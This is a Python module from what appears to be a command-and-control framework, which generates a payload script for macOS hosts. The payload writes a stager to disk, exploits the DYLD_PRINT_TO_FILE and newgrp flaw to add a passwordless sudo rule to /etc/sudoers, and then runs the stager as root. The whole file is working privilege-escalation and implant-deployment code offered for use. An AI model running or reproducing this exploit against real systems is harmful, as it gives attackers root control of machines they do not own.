import logging

from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult

log = logging.getLogger(__name__)


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        # the Python script itself, with the command to invoke
        #   for execution appended to the end. Scripts should output
        #   everything to the pipeline for proper parsing.
        #
        # the script should be stripped of comments, with a link to any
        #   original reference script included in the comments.
        listenername = context.params["Listener"]
        user_agent = context.params["UserAgent"]

        launcher = context.main_menu.stagergenv2.generate_launcher(
            listenername,
            language="python",
            user_agent=user_agent,
        )
        if launcher == "":
            log.error("Error in launcher generation")
        launcher = launcher.replace('"', '\\"')
        fullPath = context.params["WriteablePath"] + context.params["FileName"]
        fileName = context.params["FileName"]
        return ModuleResult(
            data=f"""
import os
print("Writing Stager to {fileName}...")
file = open("{fullPath}","w")
file.write("{launcher}")
file.close()
print("Attempting to execute stager as root...")
try:
	os.system("echo 'echo \\"$(whoami) ALL=(ALL) NOPASSWD:ALL\\" >&3' | DYLD_PRINT_TO_FILE=/etc/sudoers newgrp; sudo /bin/sh {fullPath} &")
	print("Successfully ran command, you should be getting an elevated stager")
except:
	print("[!] Could not execute payload!")

	"""
        )
